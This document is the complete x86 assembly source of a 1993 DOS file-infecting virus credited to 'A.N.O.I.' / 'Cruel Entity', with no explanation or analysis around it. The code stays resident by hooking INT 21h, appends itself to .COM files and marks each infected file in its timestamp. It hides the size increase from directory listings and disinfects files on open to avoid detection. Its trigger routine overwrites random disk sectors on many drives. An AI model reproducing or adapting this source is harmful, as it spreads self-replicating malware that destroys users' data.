











		.MODEL TINY

		.CODE

		ORG     100H

START:
		CALL    GET_RELATIVE
GET_RELATIVE:
		POP     BP

		MOV     AX,0DD22H
		INT     21H
		CMP     AX,3D33H
		JNE     NOT_INSTALLED


		DB      08DH, 56H, 52H

		JMP     DX

NOT_INSTALLED:
		MOV     AX,3521H
		INT     21H

		MOV     [BP+INT21OFFSET-GET_RELATIVE],BX
		MOV     [BP+INT21SEG-GET_RELATIVE],ES

		MOV     AX,CS
		DEC     AX
		MOV     ES,AX

		MOV     AX,ES:[3]
		SUB     AX,[BP+PARASIZE-GET_RELATIVE]
		MOV     ES:[3],AX

		MOV     AX,[BP+PARASIZE-GET_RELATIVE]
		SUB     ES:[12H],AX

		MOV     ES,ES:[12H]
		PUSH    ES
		LEA     SI,[BP-3]

		MOV     DI,100H
		MOV     CX,[BP+BODY_LENGTH-GET_RELATIVE]
		REP     MOVSB

		POP     DS

		MOV     AX,2521H
		MOV     DX, OFFSET INT21
		INT     21H

RESTORE_CARRIER:
		PUSH    CS
		PUSH    CS
		POP     DS
		POP     ES
		LEA     SI,[BP+RESTORE_BYTES-GET_RELATIVE]
		MOV     CX,3
		MOV     DI,100H
		REP     MOVSB
		SUB     DI,3
		JMP     DI

DB      'SIMPLE SIMON MET A PIEMAN GOING TO THE FAIR SAID SIMPLE SIMON TO '
DB      'THE PIEMAN LET ME TAKE YOUR WARE'

ACTIVATE:
		CMP     DH,0
		JNE     NO_ACTIVATE
		CMP     DL,5
		JA      NO_ACTIVATE

		PUSHF
		PUSH    BX
		CALL    GET_RANDOM

		MOV     CX,0AH
		XOR     DX,DX
		DIV     CX
		MOV     DX,AX
		MOV     AL,2
		MOV     CX,1
		MOV     BX,OFFSET ANOI
DRIVE_NEXT:
		INT     26H

		POPF
		INC     AL

		CMP     AL, 25
		JNE     DRIVE_NEXT

		POP     BX
		POPF
		JMP     SHORT NO_ACTIVATE

		DB      '(C)1993 CRUEL ENTITY'

INT21:
		PUSHF
		CMP     AX, 0DD22H
		JZ      INST_CHK
		CMP     AH,11H
		JZ      FCB_FILTER
		CMP     AH,12H
		JZ      FCB_FILTER
		CMP     AH,4EH
		JZ      GO_LISTING_FILTER
		CMP     AH,4FH
		JZ      GO_LISTING_FILTER
		CMP     AH,3DH
		JZ      GO_FILE_OPEN
		CMP     AH,3EH
		JZ      GO_FILE_CLOSE
		CMP     AH,2CH
		JZ      GET_TIME

		PUSH    AX
		PUSH    CX
		PUSH    DX
		MOV     AH, 2CH
		INT     21H

		CMP     CL,0
		JZ      ACTIVATE

NO_ACTIVATE:
		POP     DX
		POP     CX
		POP     AX

GET_TIME:
		CMP     AH,36H
		JNE     _PASS_INT

		PUSH    BP
		MOV     BP,OFFSET LOC_20
		JMP     BP
_PASS_INT:
		POPF
PASS_INT:
		DB      0EAH
INT21OFFSET     DW      0
INT21SEG        DW      0

GO_LISTING_FILTER:
		PUSH    BP
		MOV     BP,OFFSET LISTING_FILTER
		JMP     BP

GO_FILE_OPEN:
		PUSH    BP
		MOV     BP,OFFSET FILE_OPEN
		JMP     BP
GO_FILE_CLOSE:
		PUSH    BP
		MOV     BP,OFFSET FILE_CLOSE
		JMP     BP

INST_CHK:
		POPF
		MOV     AX,3D33H
		IRET

CALL_DOS:
		JMP     DWORD PTR CS:[INT21OFFSET]
		DB      0C3H

FCB_FILTER:
		POPF
		PUSHF

		PUSH    CS
		CALL    CALL_DOS


		CMP     AL,0FFH

		JE      EXIT_FCB_FILTER
MATCH_FOUND:
		PUSHF
		PUSH    AX
		PUSH    BX
		PUSH    CX
		PUSH    DX
		PUSH    SI
		PUSH    DI
		PUSH    DS
		PUSH    ES
		PUSH    BP

		MOV     AH,2FH
		INT     21H

		PUSH    ES
		POP     DS

		MOV     SI,BX

		ADD     SI,10H




		LODSW
		CMP     AX,'OC'
		JNE     NO_FCB_FILTER

		LODSB
		CMP     AL,'M'
		JNE     NO_FCB_FILTER

		MOV     SI,BX
		ADD     SI,26H











		LODSW
		CMP     AX,0
		JNE     NO_FCB_FILTER

		MOV     SI,BX
		ADD     SI,1EH

		LODSW
		AND     AL,1FH
		CMP     AL,0AH
		JE      PROCEED_FCB_FILTER

		MOV     DX,OFFSET LOC_17
		JMP     DX
PROCEED_FCB_FILTER:
		MOV     SI,BX
		ADD     SI,24H






		MOV     DI,SI
		LODSW
		SUB     AX,CS:BODY_LENGTH
		JZ      NO_FCB_FILTER
		STOSW

NO_FCB_FILTER:
		POP     BP
		POP     ES
		POP     DS
		POP     DI
		POP     SI
		POP     DX
		POP     CX
		POP     BX
		POP     AX
		POPF

EXIT_FCB_FILTER:
		RETF    2

DB      '%%% MY LITTLE PONY %%% '
DB      'COPYRIGHT(C) 1993 A.N.O.I. %%%'

LOC_17:
		MOV     SI,BX
		ADD     SI,8
		PUSH    CS
		POP     ES
		MOV     CX,0AH
		MOV     DI,OFFSET SOMETHING

LOCLOOP_18:
		CMP     BYTE PTR ES:[DI],' '
		JE      LOC_19
		ADD     DI,8
		LOOP    LOCLOOP_18

		JMP     SHORT NO_FCB_FILTER
LOC_19:
		MOV     CX,8
		REP     MOVSB
		JMP     SHORT NO_FCB_FILTER

LOC_20:
		POP     BP
		PUSH    AX
		PUSH    BX
		PUSH    CX
		PUSH    DX
		PUSH    SI
		PUSH    DI
		PUSH    DS
		PUSH    ES
		PUSH    BP

		PUSH    CS
		PUSH    CS
		POP     DS
		POP     ES

		MOV     DI,OFFSET SOMETHING
		MOV     CX,0AH

LOCLOOP_21:
		CMP     BYTE PTR [DI],' '
		JE      LOC_22
		PUSH    DI
		PUSH    CX
		MOV     SI,DI
		CALL    TRY_INFECT
		POP     CX
		POP     DI
		ADD     DI,8
		LOOP    LOCLOOP_21

LOC_22:
		PUSH    CS
		POP     ES
		MOV     DI,OFFSET SOMETHING
		MOV     CX,5CH
		MOV     AL,' '
		REP     STOSB
		POP     BP
		POP     ES
		POP     DS
		POP     DI
		POP     SI
		POP     DX
		POP     CX
		POP     BX
		POP     AX
		POPF
		JMP     PASS_INT

TRY_INFECT:




		MOV     DI,OFFSET FILENAME
		MOV     CX,8

COPYLOOP2:
		LODSB
		CMP     AL,' '
		JE      ENDCOPY2
		STOSB
		LOOP    COPYLOOP2
ENDCOPY2:

		MOV     AL,'.'
		STOSB
		MOV     AL,'C'
		STOSB
		MOV     AL,'O'
		STOSB
		MOV     AL,'M'
		STOSB
		MOV     AL,0
		STOSB

		PUSH    CS
		POP     DS

		MOV     AX,4300H
		MOV     DX,OFFSET FILENAME
		INT     21H

		JNC     GOT_ATTRIBUTES
		RETN
GOT_ATTRIBUTES:
		PUSH    CX
		XOR     CX,CX
		MOV     AX,4301H
		INT     21H

		MOV     AX,3D02H
		MOV     DX,609H
		PUSHF

		PUSH    CS
		CALL    CALL_DOS

		MOV     BX,AX

		MOV     AX,5700H
		INT     21H

		PUSH    DX
		PUSH    CX
		AND     CL,1FH
		CMP     CL,0AH
		JNE     CONTINUE_INFECT

		MOV     DX,OFFSET EXIT_INFECT
		JMP     DX
CONTINUE_INFECT:
		MOV     AH,3FH
		MOV     CX,3
		MOV     DX,OFFSET RESTORE_BYTES
		INT     21H

		MOV     AX,4202H
		XOR     DX,DX
		XOR     CX,CX
		INT     21H

		SUB     AX,3

		MOV     JMP_DATA,AX
		MOV     AH,40H
		MOV     DX,100H
		MOV     CX,BODY_LENGTH
		INT     21H

		MOV     AX,4200H
		XOR     DX,DX
		XOR     CX,CX
		INT     21H

		MOV     AH,40H
		MOV     CX,3
		MOV     DX,OFFSET JMP_OP
		INT     21H

EXIT_INFECT:
		POP     CX
		POP     DX
		AND     CL,0E0H
		OR      CL,0AH
		MOV     AX,5701H
		INT     21H




		MOV     AH,3EH
		PUSHF
		PUSH    CS
		CALL    CALL_DOS

		MOV     AX,4301H
		MOV     DX,OFFSET FILENAME
		POP     CX
		INT     21H

		RET

LISTING_FILTER:
		POP     BP
		POPF
		PUSHF
		PUSH    CS
		CALL    CALL_DOS
		JNC     HANDLE_MATCH_FOUND
		RETF    2
HANDLE_MATCH_FOUND:
		PUSHF
		PUSH    AX
		PUSH    BX
		PUSH    CX
		PUSH    DX
		PUSH    SI
		PUSH    DI
		PUSH    DS
		PUSH    ES
		PUSH    BP
		MOV     AH,2FH
		INT     21H

		PUSH    ES
		POP     DS
		MOV     SI,BX

		PUSH    CS
		POP     ES

		ADD     SI,1EH

		MOV     DI,OFFSET FILENAME
		MOV     CX,25

COPYLOOP:
		LODSB
		CMP     AL,0
		JE      END_COPY
		STOSB
		LOOP    COPYLOOP

END_COPY:
		MOV     AL,0
		STOSB

		PUSH    DS
		POP     ES
		PUSH    CS
		POP     DS

		MOV     SI,DI
		SUB     SI,4


		LODSW
		CMP     AX,'OC'
		JE      STARTS_WITH_CO
		CMP     AX,'OC'
		JNE     NO_LISTING_FILTER
STARTS_WITH_CO:
		LODSB
		CMP     AL,'M'
		JE      COM_FILE
		CMP     AL,'M'
		JNE     NO_LISTING_FILTER
COM_FILE:
		PUSH    ES
		POP     DS
		MOV     SI,BX
		ADD     SI,1CH
		LODSW
		CMP     AX,0




		JNE     NO_LISTING_FILTER

		MOV     SI,BX
		ADD     SI,16H
		LODSW
		AND     AL,1FH
		CMP     AL,0AH
		JNE     NO_LISTING_FILTER

		MOV     SI,BX
		ADD     SI,1AH

		MOV     DI,SI
		LODSW
		SUB     AX,CS:BODY_LENGTH
		JZ      NO_LISTING_FILTER
		STOSW
NO_LISTING_FILTER:
		POP     BP
		POP     ES
		POP     DS
		POP     DI
		POP     SI
		POP     DX
		POP     CX
		POP     BX
		POP     AX
		POPF
		RETF    2

FILE_OPEN:
		POP     BP
		PUSH    AX
		PUSH    BX
		PUSH    CX
		PUSH    DX
		PUSH    SI
		PUSH    DI
		PUSH    BP
		PUSH    DS
		PUSH    ES

		MOV     AL,'.'
		PUSH    DS
		POP     ES
		MOV     DI,DX

		MOV     CX,32H
		REPNE   SCASB
		MOV     SI,DI
		LODSW
		CMP     AX,'OC'
		JE      PFFFF_THIS_IS_BORING
		CMP     AX,'OC'
		JE      PFFFF_THIS_IS_BORING

		MOV     DX,OFFSET EXIT_DISINFECT
		JMP     DX

PFFFF_THIS_IS_BORING:
		LODSB
		CMP     AL,'M'
		JE      TRY_DISINFECT
		CMP     AL,'M'
		JNE     EXIT_DISINFECT
TRY_DISINFECT:
		MOV     AX,3D02H
		PUSHF
		PUSH    CS
		CALL    CALL_DOS

		JC      EXIT_DISINFECT

		MOV     BX,AX

		PUSH    CS
		POP     DS
		PUSH    CS
		POP     ES
		MOV     AX,5700H
		INT     21H

		AND     CL,1FH
		CMP     CL,0AH
		JNE     EXIT_DISINFECT
		MOV     AX,4202H
		XOR     DX,DX
		XOR     CX,CX
		INT     21H

		PUSH    AX
		SUB     AX,3
		MOV     DX,AX
		MOV     AX,4200H
		MOV     CX,0
		INT     21H

		MOV     AH,3FH
		MOV     CX,3
		MOV     DX,OFFSET BUF
		INT     21H

		MOV     AX,4200H
		XOR     CX,CX
		XOR     DX,DX
		INT     21H

		MOV     AH,40H
		MOV     CX,3
		MOV     DX,OFFSET BUF
		INT     21H

		POP     DX
		SUB     DX,BODY_LENGTH
		MOV     AX,4200H
		MOV     CX,0
		INT     21H

		MOV     AH,40H
		MOV     CX,0
		INT     21H

		MOV     AH,3EH
		PUSHF
		PUSH    CS
		CALL    CALL_DOS
EXIT_DISINFECT:
		POP     ES
		POP     DS
		POP     BP
		POP     DI
		POP     SI
		POP     DX
		POP     CX
		POP     BX
		POP     AX
		POPF
		PUSHF
		PUSH CS
		CALL    CALL_DOS
		RETF    2

FILE_CLOSE:
		POP     BP
		PUSH    AX
		PUSH    BX
		PUSH    CX
		PUSH    DX
		PUSH    SI
		PUSH    DI
		PUSH    BP
		PUSH    DS
		PUSH    ES



		MOV     AX,1220H
		INT     2FH
		MOV     BL,ES:[DI]
		MOV     AX,1216H
		INT     2FH

		MOV     BP,DI
		ADD     DI,28H

		PUSH    ES
		POP     DS
		MOV     SI,DI
		LODSW
		CMP     AX,'OC'


		JNE     EXIT_DISINFECT
		LODSB
		CMP     AL,'M'
		JNE     EXIT_DISINFECT

		MOV     SI,BP
		ADD     SI,20H
		PUSH    CS
		POP     ES
		CALL    TRY_INFECT
		JMP     SHORT EXIT_DISINFECT

GET_RANDOM:
		PUSH    DX
		PUSH    CX
		PUSH    BX
		IN      AL,40H
		ADD     AX,0
		MOV     DX,0
		MOV     CX,7

RANDOMLOOP:
		SHL     AX,1
		RCL     DX,1
		MOV     BL,AL
		XOR     BL,DH
		JNS     NO_SIGN
		INC     AL
NO_SIGN:
		LOOP    RANDOMLOOP

		POP     BX
		MOV     AL,DL
		POP     CX
		POP     DX
		RETN

ANOI            DB      '>>>  A.N.O.I  <<<'

BUF             DB      3 DUP (0)

BODY_LENGTH       DW      (ENDVIRUS-START)

PARASIZE        DW      'D'

SOMETHING       DB      '                                '
		DB      '                                '
		DB      '                '

FILENAME        DB      12 DUP (0)

JMP_OP          DB      0E9H
JMP_DATA        DW      0
RESTORE_BYTES   DB      90H
		DB      0CDH, 20H
ENDVIRUS:

		END     START
